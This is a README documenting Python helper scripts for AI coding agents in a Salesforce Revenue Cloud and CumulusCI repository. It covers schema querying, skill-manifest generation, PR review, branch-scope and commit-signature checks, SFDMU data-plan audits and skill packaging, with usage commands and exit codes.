# AI Agent Tooling Scripts

Scripts that support AI agent workflows by providing queryable interfaces to
project data and auto-generating reference documentation for AI skills.

These scripts are consumed by AI agents and the progressive-disclosure skill
system (`skills/`). They are **not** part of the CCI deployment
pipeline and work with any AI coding agent.

---

## Scripts

### `query_erd.py`

CLI tool for querying the integrated Revenue Cloud and Contracts CLM model.
It combines `docs/erds/erd-data.json` with the separately sourced
`docs/erds/contracts-erd-data.json` — Release 264 (Winter '27, API v68.0):
305 objects, 4,736 platform fields, 1,164 verified relationship edges across
10 domains (custom fields excluded). The combined view also exposes 1,026
reference fields — see the "Reference Fields" line in `query_erd.py stats`.
Avoids loading the schema JSON files directly into AI context.

The `revenue-cloud-data-model` skill carries generated copies of the tool and its two data files, so it runs without a clone.
Change the tool or the data here, then run `sync_skill_copies.py`, below.

The integrated count is hardcoded prose and is checked against both source datasets
and the checked-in viewer. The Revenue Cloud base counts remain documented in the
data-model and ERD reference pages; this CLI describes the combined viewer model.

The core Revenue Cloud counts remain documented in the reference files below; this file describes the combined viewer model:

| File | Carries | Gated by `tests/erd/test_erd_doc_counts.py` |
|---|---|---|
| `scripts/ai/README.md` (this file) | combined viewer objects, fields, relationships, and reference fields | the combined triple and reference-field total, yes |
| `docs/erds/README.md` | objects, fields, relationships | yes, prose **and** the Statistics bullets |
| `skills/revenue-cloud-data-model/SKILL.md` | objects, fields, relationships | yes |
| `skills/schema-validation/SKILL.md` | objects, fields, relationships | yes |

`python tests/erd/test_erd_doc_counts.py` checks the base citations in the three core
reference pages and checks this file's combined viewer total against both JSON sources.
Reference-field totals and the org-describe pair remain separate figures from the
viewer totals; do not substitute one for another.

`query_erd.py stats` is the generated source for the integrated viewer counts —
reconcile against it, not against another doc.

```bash
python scripts/ai/query_erd.py describe Product2         # fields, relationships, domain
python scripts/ai/query_erd.py relationships Product2     # all objects linked to/from Product2
python scripts/ai/query_erd.py domain Billing             # all objects in a domain
python scripts/ai/query_erd.py path Product2 Invoice      # relationship path between two objects
python scripts/ai/query_erd.py search "usage"             # fuzzy object/field search
python scripts/ai/query_erd.py stats                      # domain counts summary
```

It exits 0 with the answer, also when nothing was found, and 2 with a message on stderr for a wrong command or data it cannot read.
A word such as `-x` is read as an option and refused, unless `--` stands before it: `search -- -x`.

**Data source:** `docs/erds/erd-data.json` and `docs/erds/contracts-erd-data.json`
**Used by:** `skills/revenue-cloud-data-model/SKILL.md`

### `generate_cci_reference.py`

Parses `cumulusci.yml` and generates three auto-updating reference files for the
CCI orchestration skill. Run after editing `cumulusci.yml` to keep AI agent
knowledge current.

```bash
python scripts/ai/generate_cci_reference.py                # regenerate all 3 files
python scripts/ai/generate_cci_reference.py --tasks-only    # just tasks-reference.md
python scripts/ai/generate_cci_reference.py --flows-only    # just flows-reference.md
python scripts/ai/generate_cci_reference.py --flags-only    # just feature-flags.md
python scripts/ai/generate_cci_reference.py --dry-run       # preview without writing
```

**Data source:** `cumulusci.yml`
**Outputs:**
- `skills/cci-orchestration/references/tasks-reference.md` — all tasks by group
- `skills/cci-orchestration/references/flows-reference.md` — all flows with step trees
- `skills/cci-orchestration/references/feature-flags.md` — feature flags with usage index

**Used by:** `skills/cci-orchestration/SKILL.md`

### `skill_manifest.py`

Resolves and validates the cross-repo skill manifest (`.claude/skill-manifest.yml`)
that links Foundations and PMOS. Uses PyYAML when available; otherwise it falls
back to a **minimal fallback** parser that supports baseline diagnostics only
(file presence, high-level manifest keys, repo discovery, and skill/grounding
path listing).

```bash
python scripts/ai/skill_manifest.py --check              # validate the manifest resolves
python scripts/ai/skill_manifest.py --list-skills foundations
```

`--check` resolves every path-shaped value in the Foundations section, with one documented
exemption: `.agents/artifacts/` is a separate **private** repo that the main one gitignores,
and the working-documents rule requires generated working documents to live there, so
tracked files legitimately cite paths inside it. Those references are audited normally when
the private tree is present — a typo on a workstation still fails — and **reported as
unaudited**, with the run passing, when it is absent. Without that split, `--check` failed on
every fresh clone and in CI while passing on the one workstation holding the clone, which is
what made it unfit to be a gating check. Covered by `tests/test_skill_manifest_audit.py`.

`--check` also fails when `foundations.skills`, the `AGENTS.md` skill list or the router in
`skills/README.md` is not what `generate_skill_manifest.py` would write, so a new
skill, sub-file or link to another skill that was never added to them fails the gate.

It also checks the hand-kept fields consumers read. On any skill entry: `visibility`
(`public`, `internal` or `artifacts`; default `public`) must be `public`, because this
manifest is public and the other two belong only in a private overlay; `home` (default: the
section the entry is in) must name a repo section, `foundations` or `pmos`; `ssot_domain`
must be a list of non-empty strings, and no two entries may claim the same domain. Each
`foundations.condensations` item is `{path, canonical}`: both files must exist and no `path`
may repeat.

### `generate_skill_manifest.py`

Regenerates the parts of `foundations.skills` that the skill tree can prove, and the two
skill indexes. Run it after adding a skill folder or a skill sub-file, or editing a skill's
`metadata:`; it needs only the standard library.

```bash
python scripts/ai/generate_skill_manifest.py            # rewrite the manifest and both indexes
python scripts/ai/generate_skill_manifest.py --check    # exit 1 and print the diff instead
```

- **Generated:** one entry per `skills/<id>/SKILL.md`, its `path`, its `version`
  (right after `path`, copied from the SKILL.md `metadata:` map; removed when the skill has
  none), and its `sub_skills` (every other `.md` in the folder that git tracks or would add,
  minus `auto_generated_subfiles`). Listed files keep their order, new files follow in path
  order, and a listed file inside the folder is dropped only when it is gone (a declaring
  skill's `references/org-needs.md` is listed before the run writes it). A new
  skill's entry takes its `purpose` from the SKILL.md `description`. `related_skills`
  lists, sorted, the other skills its SKILL.md or sub-files link to: a Markdown link
  outside code and comments (read as `analyze_agent_tooling.py`'s link check reads
  them) whose target, resolved against the linking file (`#fragment` dropped; URLs and
  absolute paths skipped), lands in another skill folder.
  It goes after `sub_skills`, is left out when empty, and is rewritten whole each run.
  There is no `cliTools` field: nothing reads one, and it would be a hand-kept list.
- **Kept as written:** `purpose` once set, every other field, comments, `sub_skills` items
  outside the skill folder, and everything outside `foundations.skills`.
- **Left for a person:** a skill list outside the shape it edits (entries at `    - id:`,
  fields at six spaces, list items and comments at eight; a comment between entries is
  the usual cause), an entry whose folder is gone, a `sub_skills` list holding a comment,
  a non-empty inline list, a new file whose name would need YAML quoting, a skill PMOS
  consumes (non-empty `consumed_by_pmos`) with no metadata `version`, or a `version` that
  is not `MAJOR.MINOR.PATCH`. Each is reported and left unchanged, and the run then
  writes nothing at all, in the manifest or in an index. A new skill whose
  description is missing, cannot be decoded, or has both quote kinds gets no entry, so the
  check keeps failing until the description or a hand-written entry fixes it.

- **Skill indexes:** the `AGENTS.md` list under `## AI Agent Skill Index` and the router
  tables under `## Skill Router` in `skills/README.md` are rewritten between their
  `<!-- BEGIN GENERATED: skill index ... -->` and `<!-- END GENERATED: skill index -->`
  lines, from each SKILL.md's front-matter `metadata:` map (two-space keys, one-line
  values, double-quoted by convention): `area` (`knowledge`, `configuration`,
  `transactions`, `builds`, `enablement`, `maintenance` or `integrations`), `title` (the
  router's Skill column and its sort key; `AGENTS.md` sorts by id), `router` (its "I need to..." cell; write a
  literal `|`, it is escaped) and an optional `index_note` (after the id in `AGENTS.md`).
  Values follow `analyze_agent_tooling.py`'s front-matter rules, except that a
  double-quoted value may escape only `"` and `\` (as `\"` and `\\`), with nothing after the
  closing quote. Missing or unknown metadata, an
  undecodable value, or a missing or repeated marker is reported and nothing is written.
  Bytes outside the markers are kept. In a `SKILL.md` a marker quoted inside a code fence is
  an example; in `AGENTS.md` and the router every line counts, so a quoted copy is refused
  as a repeated marker.

- **Org needs:** a skill's `org_needs` metadata key names what an org must hold
  before the skill's commands and scripts run: ids from `config/org_needs.json`,
  comma-separated with no spaces, or `"none"`. A skill with `writes_org: "true"` must have it
  (`ORG_NEEDS_NOT_DECLARED_YET`, the list of skills let off, is empty); for any other skill it is optional. The generator copies the key into the manifest
  entry, writes the skill's `references/org-needs.md` whole (each need's title, its queries,
  what they return when the need is met and where it comes from, then what to do when one is
  not met) and lists it under the entry's `sub_skills`, and ends the skill's Needs region
  with one **Org needs** line that points to the file. `"none"`, or no key, means no file and
  no line. Reported, with nothing
  written: a missing key on a skill that writes to an org, a malformed value (empty, `none` beside an id, a repeated id, a space), an id the
  registry does not define, a registry need no skill names, a registry file that is not
  `{"version": 1, "needs": {...}}`, writes a key twice or holds text that is not valid UTF-8
  (an unpaired surrogate escape), a malformed entry, a `references/org-needs.md` the
  generator did not write (one that does not open with a `# ` heading, a blank line and an
  org needs BEGIN marker; nothing below the third line is read) or one in a skill that declares
  no need, a `SKILL.md` that still
  holds an org needs marker, a `from` folder that
  does not hold the file the item's type maps to (for a record, a row of `<sobject>.csv` with
  those values), and a `scratch_feature` that no org definition under `orgs/` lists. The
  registry names no build flag. The rules for what is a need are in
  `skills/skill-authoring/SKILL.md` → **Org needs**. `scripts/report_org_needs.py` builds on this
  module: it explains a need, or runs the queries against an org.

It edits lines rather than reloading and dumping YAML, which would drop the manifest's
comments. It leaves no file empty or half-written: it encodes every output and stages it
beside its target before it replaces any file, so a failure up to there leaves the manifest,
`AGENTS.md`, the router and every `SKILL.md` as they were. A failure while it replaces them
can leave some replaced and some not; the run names both and exits 1, and a rerun finishes
it. Covered by `tests/test_generate_skill_manifest.py`.

**Data source:** `.claude/skill-manifest.yml`
**Used by:** `skills/pmos-integration/SKILL.md`, `pr_gate.py`

### `analyze_agent_tooling.py`

The single, tool-agnostic analyzer for the repository's AI-agent layer. It uses
positional subcommands (like `query_erd.py`) and imports only the Python
standard library at import time, so the gate runs in a fresh checkout before
CumulusCI/PyYAML are installed.

```bash
python scripts/ai/analyze_agent_tooling.py            # 'check' (default)
python scripts/ai/analyze_agent_tooling.py check       # baseline static checks (stdlib-only gate)
python scripts/ai/analyze_agent_tooling.py report      # write Markdown report + JSON scorecard
python scripts/ai/analyze_agent_tooling.py coverage    # write rule/skill coverage matrix
python scripts/ai/analyze_agent_tooling.py all         # check, then report, then coverage
```

Two check modes:

- **Baseline static checks** (`check`) — stdlib-only, no third-party
  dependencies. Verifies required agent entry points, `scripts/ai/*.py`
  syntax, the stdlib-only import invariant, dependency-guidance messages,
  manifest high-level keys, that every file the manifest lists under a skill's
  `auto_generated_subfiles` exists and that its "Auto-generated … by" line names an existing script, that every skill
  sub-file is registered by its parent `SKILL.md`, that the File-Specific Rules
  table is readable, that every rule file is valid UTF-8 and every rule mapped to
  a skill has an `OWNER_KEYWORDS` owner. A stand-alone rule that matches no
  keyword defaults to Repository Integration; one that matches, such as
  `apex-classes.mdc`, takes that owner. The check also fails if a keyword infers
  a different owner than a recommended rule declares. And it verifies that this
  README documents the check modes. Exits
  non-zero on any failure, so it is safe to run as a CI/scheduled gate.

  Launch checks also enforce skill discovery metadata, exact relative native-link
  targets and Git symlink mode, and a **25,000-byte** `AGENTS.md` ceiling. **Skill
  index parity** fails when a skill directory is missing from the `AGENTS.md` index
  (code spans in list items, and the indented lines they wrap onto, of the
  `## AI Agent Skill Index` section, before the next heading of any level and outside
  fenced code), when that index names a skill or path that does not exist,
  or when a skill has no `[...](<name>/SKILL.md)` link in the `## Skill Router` section of
  `skills/README.md` (outside fenced code). **Script reference parity** fails
  when a `scripts/<dir>/` with a tracked `README.md` has no row in the `skills/README.md`
  `## Script Reference` table (code spans in table rows, outside fenced code) and no
  entry, with its reason, in `SCRIPT_REFERENCE_EXEMPT`, or when a row names a
  path under `scripts/` that Git does not track. Stage
  new adapter links before running the check. Symlink-less copies can use the
  documented plain-file consumption fallback, but cannot pass native-link validation.

  Local file links are checked in `README.md`, `AGENTS.md`, `.agents/README.md`,
  the Copilot pointer, the native-discovery guide, and every canonical skill
  Markdown file (including sub-files). This covers inline links/images and
  reference definitions, including URL-encoded paths and angle-bracket paths
  with spaces. Bare destinations support one balanced parentheses level. Fenced/indented code,
  inline code and HTML comments are excluded. External URLs, anchor fragments,
  HTML links and links into private `.agents/artifacts/` are not validated;
  private exclusions are counted in the result. This is a scoped navigation
  check, not a full Markdown parser or a scan of the entire reference corpus.
  The PR gate selects the baseline on every change so a target-only deletion
  cannot bypass it. Regression fixtures run in `tests/test_agent_launch_checks.py`.

  **Skill cited paths** fails when a code span in a skill's Markdown names a repository
  path that Git does not track. A path is any word in the span whose first segment is a
  tracked top-level folder. An `#anchor`, `:line` or `::NAME` suffix is ignored, and for a
  glob or a placeholder (`tasks/rlm_<name>.py`) only the folders before it must exist.
  Stage a new file before running the check. Two kinds are read in fenced and indented code
  too: a path that starts with `<skill_dir>`, the citing skill's folder, and one that starts
  with `scripts/` or `skills/<skill>/scripts/`. `scripts/` always means the top-level folder,
  so a skill's own script is written `<skill_dir>/scripts/x.py`. Any other path is never
  checked: `references/x.md`, `../other/x.md`, one whose top-level folder is misspelled, or
  any other in code. Comments and the generated references are not read. A skill's own `tests/` shares a name with a
  top-level folder, so it is looked up in the skill's folder too. A path that is absent on purpose (run-time output, another repository, a
  removed file the text warns about) needs an entry, with its reason, in
  `CITED_PATH_ALLOWLIST`; limit the entry to the citing file unless it covers a whole
  class of paths. `PUBLISHED_COPY_OMITS` names the folders the published copy leaves out
  (`orgs/internal/`, `orgs/tfid/`): a path in one passes only where the folder holds nothing
  but Markdown, as in that copy, so here a missing file in it still fails.

  The sub-file registration check guards a structural invariant: the parent
  `SKILL.md` is the *only* registry for sub-files, since `AGENTS.md` carries no
  second-level index. A sub-file its parent does not name is unreachable from
  every documented entry point, so adding one without linking it fails the gate.
  Register it as a code span or Markdown link; a mention in prose does not count.

  The rule-table check exists because `check` is the only leg that runs on a
  pull request. It asserts the *outcome* — rows actually parsed, matched to the
  `.cursor/rules/*.mdc` files by name (no unlisted rule, no row for a missing
  one), with every row naming a skill or an explicit stand-alone note and every
  skill target resolving on disk — rather than merely that the heading is
  present. The failure this repo produces is "keep the heading as a
  pointer, move the table", which parses to zero rows and would otherwise render
  a coverage matrix claiming every rule is unlisted.
- **Full generated-reference checks** (`check --full-generated-reference-checks`)
  — additionally dry-runs `generate_cci_reference.py`, which requires
  PyYAML/CumulusCI. Skipped with clear guidance when PyYAML is absent.

PyYAML, when installed, parses the skill manifest for `check` and `report`;
without it a line-oriented fallback is used. The fallback recognises skill paths
only under `skills/`, and generated sub-files in one form only: a skill's own
`auto_generated_subfiles:` key (six spaces in) with a one-line flow list, or with one item
per line eight spaces in, each item a plain path (bare or wholly quoted). Any other line
naming that key, any item that isn't a plain path, and a backslash anywhere in the manifest
(only an escape can spell the key without its own text) fails
`required files` and `generated reference markers` rather than being read in part. With
PyYAML, so does a manifest it can't parse or a skill whose list isn't a list of paths.
`coverage` does not read the manifest.

**Outputs:**
- `docs/analysis/tooling-optimization-report.md` — report (`report`)
- `.agents/context/tooling-scorecard.json` — machine-readable scorecard (`report`)
- `.agents/context/rule-skill-coverage.md` — rule/skill coverage matrix (`coverage`)

**Used by:** `.github/workflows/agent-tooling-optimization.yml`, the `.agents/`
tool-agnostic layer.

### `pr_review.py`

Automates the *mechanical* half of the "Responding to Automated PR Reviews"
protocol in `AGENTS.md`, so review rounds reliably end with **zero unresolved
threads**. Tool-agnostic — shells out to the authenticated `gh` CLI. Repo
defaults to the current checkout (`gh repo view`); override with
`--repo owner/name`.

```bash
python scripts/ai/pr_review.py status 213                              # list unresolved threads (paginated)
python scripts/ai/pr_review.py handle 213 --comment <id> --body "Fixed in <sha> …"   # reply + 👍 + resolve
python scripts/ai/pr_review.py handle 213 --comment <id> --body "…" --no-react        # refute a false positive (no 👍)
python scripts/ai/pr_review.py verify 213                              # confirm 0 unresolved (exit 1 if any remain)
```

A failed thread read (`gh` exits non-zero on any page) stops the command with one line on
stderr, exit 1 and no thread count.

The *judgment* half stays with the agent: verify each finding against the code,
classify it real / partial / false-positive, and sweep the whole class before
resolving (see `AGENTS.md` and `skills/audit-review/SKILL.md`).

**Used by:** `AGENTS.md` §"Responding to Automated PR Reviews", the `/pr-review`
Claude command (`.claude/commands/pr-review.md`),
`skills/audit-review/SKILL.md`

### `check_branch_scope.py`

Fails a branch that carries commits it does not own — the signature of a branch
cut from a *composed* integration branch, which inherits other in-flight fixes
**in their pre-review state** and can therefore revert landed review fixes when
it merges.

```bash
python scripts/ai/check_branch_scope.py --pr 370          # both signals below
python scripts/ai/check_branch_scope.py --base origin/main # HEAD vs an explicit base
```

Two signals, because the inherited work may or may not have merged yet and each
signal is blind to one of those cases:

1. **Already upstream** — `git cherry`, patch-id equivalence (`-` = the content is
   in the base already). This is the `#264-56` signal, and it only fires once the
   other PRs have merged.
2. **Shares history with another open PR beyond the base** — if this head and
   another open PR's head join at a commit the base does not have, that shared part
   has merged nowhere yet, so signal 1 cannot see it. Needs `--pr`. Found the hard
   way: the branch for this check's own companion fix was cut from this check's
   branch, and signal 1 said clean.

   Not plain ancestry, which was the first version: that only catches a parent that
   has not *moved* since the branch was cut, and a parent which advances afterwards
   is invisible to both signals at once.

   A shared join is **symmetric**, so it cannot say by itself who inherited from
   whom. Five exclusions keep the signal off the wrong branch, and every one was a
   false positive first:

   | skipped | why |
   |---------|-----|
   | head already in the base | the release integration PR (`preview/<n>` → `main`) has the base branch *as* its head, which otherwise flags every branch up to date with base — making a stale branch read cleaner than a current one |
   | a join merged in from the other PR's base | those commits have merged there, so they are not that PR's work. A sync PR (`main` merged into `preview/<n>`; first seen in #471) shares main's merged commits with every open PR cut from `main` and was reported as stacked on all of them. Only a join reached through a merge (off this head's first-parent line) qualifies: the other base may itself be an unmerged integration branch, and a branch *built on* it still carries that work on its first-parent line, so it is still reported |
   | a fork's head | not in this checkout; the `<remote>/<branch>` fallback would resolve a fork PR on a branch named `main` to *our* `main` |
   | a PR that targets **this** branch | that is a declared child stack. History cannot tell it from a parent: a child cut from our `B` while we advance to `C` is the same graph. Without it, a parent PR failed its own gate as soon as it took a review fix |
   | a descendant of this head | the unmoved form of the same case |

   What is left — diverged, not a declared child — is reported but **not attributed**:
   the output says direction is not derivable and prescribes no rebuild, because
   telling a branch to rebuild over commits that may be its own is how a gate gets
   bypassed.

A clean result means "neither known contamination shape is present", not "this
branch owns every commit" — `git cherry`'s `+` only says no patch-equivalent commit
was found upstream. The residual gap: an inherited commit whose upstream
counterpart was **amended or squash-combined** before merging has different
content (so signal 1 finds no match) and a closed PR (so signal 2 does not list
it). It did not arise in `#264-56` — all five inherited commits were
patch-identical to their merged versions — but the diff review still has to happen.

Two weaker checks were tried and rejected — `merge-base --is-ancestor` against the
*base* cannot separate an inherited commit from a legitimate new one, and
subject-matching breaks on a reworded subject. Exit 0 clean, 1 findings, 2
usage/tool error (so a missing `git`/`gh` never reads as a dirty branch).

Note that a parent branch that *truly* merged (a merge commit, not squash or
rebase) is correctly not a finding: its commits are literal ancestors of the base,
so they are not in this branch's diff and there is nothing to strip.

The pre-comparison fetch **fails closed**: if it cannot reach the remote, the check
exits 2 rather than comparing the stale ref it just failed to refresh. That matters
because the stale-base case reports *clean* — so a swallowed fetch error would
reinstate the exact false negative the fetch exists to prevent, and it would do so
precisely when something is wrong (offline, dead credential). Skipping the fetch is
still available, but only by asking for it with `--no-fetch`.

Verified by `tests/test_branch_scope.py` (83 checks, throwaway repos, no network),
which reproduces the `#264-56` shape (5 inherited + 3 own → "5 of 8"), the rebase
that fixes it, a reworded inherited commit, a true-merged parent, a stale base
(which reports clean — so the fetch is load-bearing), a failing fetch (exit 2), a
slash-bearing local branch such as `release/<n>` that must not be fetched as a
remote, and the exit-code contract. Signal 2 is driven end to end through `--pr`
against a stubbed `gh`; testing only its ancestor helper let three mutations that
delete the signal outright pass. Emptying the PR loop, inverting the ancestor test
at either place, dropping `stacked` from the failure condition, disabling the
containment, other-base or fork guard (or dropping its first-parent scope), and either removing the fetch or letting it fail
silently each fail the suite.

**Used by:** `AGENTS.md` §"Merges and unintended diffs",
`skills/audit-review/SKILL.md` §"Step −1"

### `check_commit_signatures.py`

Fails a pull request that contains a commit GitHub does not mark **Verified**. Anyone
may push unsigned commits to a work branch; a PR must contain only verified commits
before it lands (todo 264). The ruleset's signature rule covers only `main`,
`preview/*` and `release/*`, so this is what flags an unsigned commit on a PR branch.

```bash
python scripts/ai/check_commit_signatures.py --pr 547                          # repo from $GITHUB_REPOSITORY or the checkout
python scripts/ai/check_commit_signatures.py --pr 547 --repo bgaldino/rlm-base-dev
```

GitHub's verdict is the source of truth: `commit.verification.verified` and `.reason`
from `GET /repos/{owner}/{repo}/pulls/{n}/commits`. It never verifies locally, because a
local `git verify-commit` cannot judge other contributors' keys. A failure lists each
unverified commit's SHA, author and reason, then the fix: set up signing, and re-sign
the PR's commits in place with CONTRIBUTING.md's recipe.

That endpoint lists at most 250 commits. Above that, or when the commits listed do not
add up to the PR's commit count, the check exits 2 rather than pass on a partial list.
Exit 0 all verified, 1 at least one unverified, 2 usage or tool error, the same contract
as `check_branch_scope.py`.

It runs in CI only, as the `Commit signatures` step of `Mechanical checks`, on
`pull_request` events. The local gate does not run it: it needs a PR number and the
GitHub API. It judges only commits GitHub already has, so run it by hand *after* pushing.

Verified by `tests/test_commit_signatures.py` (fixture API responses and a stub `gh`,
no network), part of `stdlib_offline_suites`.

**Used by:** `.github/workflows/pr-checks.yml` (step `Commit signatures`)

### `audit_data_plans.py` (in `scripts/`)

The release audit for the SFDMU plans (todo 321): every tracked plan's written declarations
against the release's `sobject describe`. It gates on a selected field or traversal the object
doesn't have, a value outside a restricted picklist, a required field a creating declaration
leaves out or blank, and a plan object the describe lacks (`object-missing`); it refuses a snapshot
whose release or API version isn't the active one; `KNOWN_FINDINGS` lists the triaged ones with their reasons. `pr_gate.py`
runs it as `data_plan_audit`, offline against the committed
`scripts/erd/schema_diff/<release>-plan-describe.json`, whenever a plan changes. Capturing a new
snapshot at the start of a release is in the schema-validation skill's
`release-data-plan-audit.md`.

```bash
python scripts/audit_data_plans.py audit                                  # committed snapshot
python scripts/audit_data_plans.py snapshot --target-org <sf_alias> --out <path>
```

Verified by `tests/sfdmu/test_audit_data_plans.py`.

### `check_sfdmu_layering.py`

Read-only checks across every data shape's SFDMU plans (qb, q3, mfg; qb/ja counts as qb for
which plans are compared, though its conflicts are filed as `qb/ja`), plus the
top-level plans every build loads (scratch_data, procedure-plans, configurator-flow), which
count as the shape `common` and are compared against all three.
`pr_gate.py` runs it as `sfdmu_layering` whenever a plan changes.

```bash
python scripts/ai/check_sfdmu_layering.py          # exit 1 on a finding
python scripts/ai/check_sfdmu_layering.py --list   # also print every shared and intra-shape conflict and yield
```

- **`lookup`:** a populated `$$` lookup-reference column, which the declaration writes, that
  SFDMU can't resolve. A `$$` lookup resolves when its parts are exactly the parent object's
  `externalId` in the same pass; it fails when it's self-referential, when the parent is keyed
  differently, or when the plan declares no parent for it. A case that does no harm,
  because the load never sends the column, is listed in `KNOWN_UNRESOLVED_LOOKUPS`.
- **`parent-key`:** a parent whose composite key has only relationship fields, with a child in the same
  pass that lacks one of those relationships. SFDMU 5.8.0 can't query that child (upstream #1218) and the
  load stops. It covers standard parent objects only. A child's relationships are those its query and key name
  (its CSV headers too for a multiselect query), those `docs/erds/erd-data.json` lists for its object, and,
  where that file is silent (an object it lacks, a custom `__r`), those its CSV headers name.
- **`shared`:** a field of a record two shapes write with different values, so the last load
  wins. Each plan's last pass and `sourceRecordsFilter` are taken into account. The known ones
  are in `KNOWN_SHARED_CONFLICTS`, one per record, field and pair of shapes that disagree, with
  qb/ja apart from qb (`--list` prints them), so a pair that agrees today fails once it drifts
  (todo 340); the
  table in `docs/analysis/sfdmu-data-shape-layering.md` summarizes them. A new conflict, or a listed one
  that no longer conflicts, fails.
  A difference isn't a conflict when one plan only creates the record (`skipExistingRecords`) and the
  other creates it too and updates the field on every load: the updater's value stands in either load
  order. `--list` prints it as `yields:`. It stays a conflict when both only create, when
  the two plans key the object on different fields, or when the updating pass is an Insert or has a WHERE,
  a `targetRecordsFilter` or `excludedFromUpdateFields`, because the first load can then win.
  The same check fails on keys two shapes create that differ only in case (SFDMU matches
  case-sensitively; `KNOWN_CASE_COLLISIONS`), and on any `deleteOldData` on an object another
  shape writes (`KNOWN_CROSS_SHAPE_DELETES`): unscoped, it deletes that shape's records on load;
  a `deleteQuery` or WHERE is listed too, after a person checks that it spares them. Each list fails on a new entry or a stale one.
  Two shapes' Updates meet on a record a third creates, and a lookup two shapes set through
  different parent keys (one an account's code, the other its name), or clears where another sets
  it, counts as a conflict. Updates keyed differently meet through a third shape's record.
  A written object whose rows carry none of its key can't be compared, so it's listed in
  `KNOWN_UNKEYED_WRITES` too; a parent Id key filled by `parent_id_lookups.json` is matched on
  its portable columns.
- **`intra`:** a field of a record two plans of **one** shape write with different values, so a
  reload of either plan on its own changes it (todo 337; qb-pcm and the retired
  qb-product-images once disagreed on 155 product images). Matched as `shared` matches, and
  labelled by plan. qb/ja isn't compared against qb/en-US, as translating qb's records is its job.
  Known ones go in `KNOWN_INTRA_SHAPE_CONFLICTS` (empty), with the same new/stale rules.
- **`filter`:** a `sourceRecordsFilter` the check can't evaluate (it reads `LIKE`, `=` and `<>`
  on one column). The plan's rows would otherwise be skipped unseen, so this fails too.

Verified by `tests/test_check_sfdmu_layering.py`.

### `check_skill_packaging.py`

Checks that the plugin manifests (`.claude-plugin/plugin.json`, `.claude-plugin/marketplace.json`,
`.codex-plugin/plugin.json`) and `skills.sh.json` all point at the one copy of the skills in
`skills/` and agree on the plugin name (the `skill_packaging` pr_gate check). It refuses
a `version` in any manifest (a pinned version keeps installed users on the cached copy; with none
the commit is the version), the keys `hooks`, `mcpServers`, `commands`, `agents`, `lspServers`
and `outputStyles`, any path at the repository root, other than `skills/` itself, that a plugin install activates by itself
(`commands/`, `agents/`, `hooks/hooks.json`, `.mcp.json`, `.lsp.json`, `output-styles/`,
`workflows/`, `themes/`, `monitors/monitors.json`, `bin/`, `SKILL.md`), and, through the zip
builder's own refusal, a symlink (on disk, or tracked by git as mode `120000` even when the
file checked out is a plain one), a submodule entry (`160000`), or a listed file that is missing
from disk or replaced by a folder in the skill tree. At a skill's root it allows only `SKILL.md`, `README.md` and the
folders `references/`, `scripts/`, `assets/`, `examples/` and `tests/`; directly under `skills/`, only its `README.md` and
folders with a `SKILL.md`. Anywhere in the repository, which a plugin install copies whole, it refuses a tracked
`.pyc` file and a tracked file in a `__pycache__` folder, by the zip builder's rule; an ignored local cache is no finding.
A `--root` that is not the top of its own repository (a folder inside another one) is refused
before anything else is checked, and a root whose top git cannot name is a problem too.
Exit 1 names each problem.

```bash
python scripts/ai/check_skill_packaging.py [--root <repo>]
```

Tested by `tests/test_check_skill_packaging.py`.

### `build_skills_zip.py`

Builds the skills zip, `rlm-base-skills-<version>.zip`: one folder per skill from
`skills/` plus the repository's `LICENSE.txt` (and `NOTICE` if there is one) at the
archive root (Apache-2.0 section 4(a); a missing, untracked or symlinked license stops the build),
taken from git-tracked files only, with the executable bit taken from git's
recorded mode (the file's own bit only when git gives none), so a CI run and a workstation build
the same bytes for the same Python and zlib. A symlink (on disk, in any folder on the way down from the repository root, or tracked by git as mode `120000`), a submodule entry (`160000`), or a
listed file that is missing or replaced by a folder (the zip would silently leave it out) stops the build and nothing is written; that includes an untracked, non-ignored one, which would not ship but is
refused on purpose. A tracked `.pyc` file, or a tracked file in a `__pycache__` folder, among the files that would
ship stops it too; an ignored local cache does not.

```bash
python scripts/ai/build_skills_zip.py --out <dir> --version <version>
```

Cutting a release (a maintainer): merge to `main`, then push a tag `skills-v<version>` on the
merged commit (for example `skills-v1.0.0`). The `Build skills zip` workflow
(`.github/workflows/skills-zip.yml`) checks the tagged commit is on `main`, builds the zip and
attaches it to a GitHub release of that tag. A manual run (Actions, Run workflow, with a version)
keeps the zip as a workflow artifact for inspection and creates no release: a manually dispatched
run's zip is not a release and is not what users download. The workflow has two jobs: `skills-zip` builds the zip with read-only contents; only the
tag-push `release` job holds `contents: write` and attaches that same zip to the release.

Tested by `tests/test_build_skills_zip.py`, which also pins the workflow's name, job, triggers, its
rerun-on-an-existing-tag and prerelease handling, and that no `${{ }}` expression sits inside a
`run:` block.

### `check_skill_size.py`

Prints the size of every skill's `SKILL.md` body, largest first: the characters after the front
matter's closing `---` (not bytes or lines). Sub-files are not measured. It marks bodies over
the 18,000-character target (`DEFAULT_LIMIT`), which leaves headroom under the length some clients
flag, and exits 0. The `skill_size` pr_gate check runs it and shows its WARN
line, which names the over-long bodies; that never fails the gate. To bring a body
down, move reference material into a sub-file under the skill's `references/` folder and list it in
`SKILL.md` (`skill-authoring`).

```bash
python scripts/ai/check_skill_size.py                      # table only; exit 0
python scripts/ai/check_skill_size.py --fail-over 18000    # exit 1 when a body is over the limit given
```

Exit 2 is a tool error (no skills found, or a file that is not UTF-8). Tests:
`tests/test_check_skill_size.py`.

### `check_rule_quotes.py`

Checks that what a Cursor rule quotes still stands in the page it quotes. A rule in `.cursor/rules/` is a
pointer: it names the page that owns the guidance and repeats a few of its blocks (list items or paragraphs) as a
Markdown quote, under a line ``From `<path>`:``. Each quoted block must be one whole block of that page, word for
word, and stand there once outside code fences. Only whitespace and the list marker may differ. The format, with an
example and the limits, is in `skill-authoring` (`cursor-rules-and-consumption.md`).

It prints one line for each problem, and each names the rule (or the directory):

- a quote that does not match: the quote and the nearest block of the page, both from just before the first
  difference, or that the page has nothing like it;
- a quote that the page has more than once, or that has no source line above it: the quote;
- a source that is missing, cannot be read, or is not in `skills/` or the repository's `AGENTS.md`, links
  followed: the quote, the source and the reason, and nothing from the file;
- a line that looks like part of a quote and is not in the one form that the check reads, or that opens or closes a
  code fence or contains `<!--`, anywhere in the rule: its line number and the reason. The rule's quotes are not
  compared until that is fixed;
- a rule with no quote, with more than five quoted blocks, or that cannot be read: the reason alone;
- a directory under `.cursor/rules/` that cannot be listed: its path.

It looks at a rule's text outside the quotes only for the source lines and those refused forms, and compares that text
with nothing. It does not compare a rule's `globs` with the table in `skills/README.md`.

```bash
python scripts/ai/check_rule_quotes.py
```

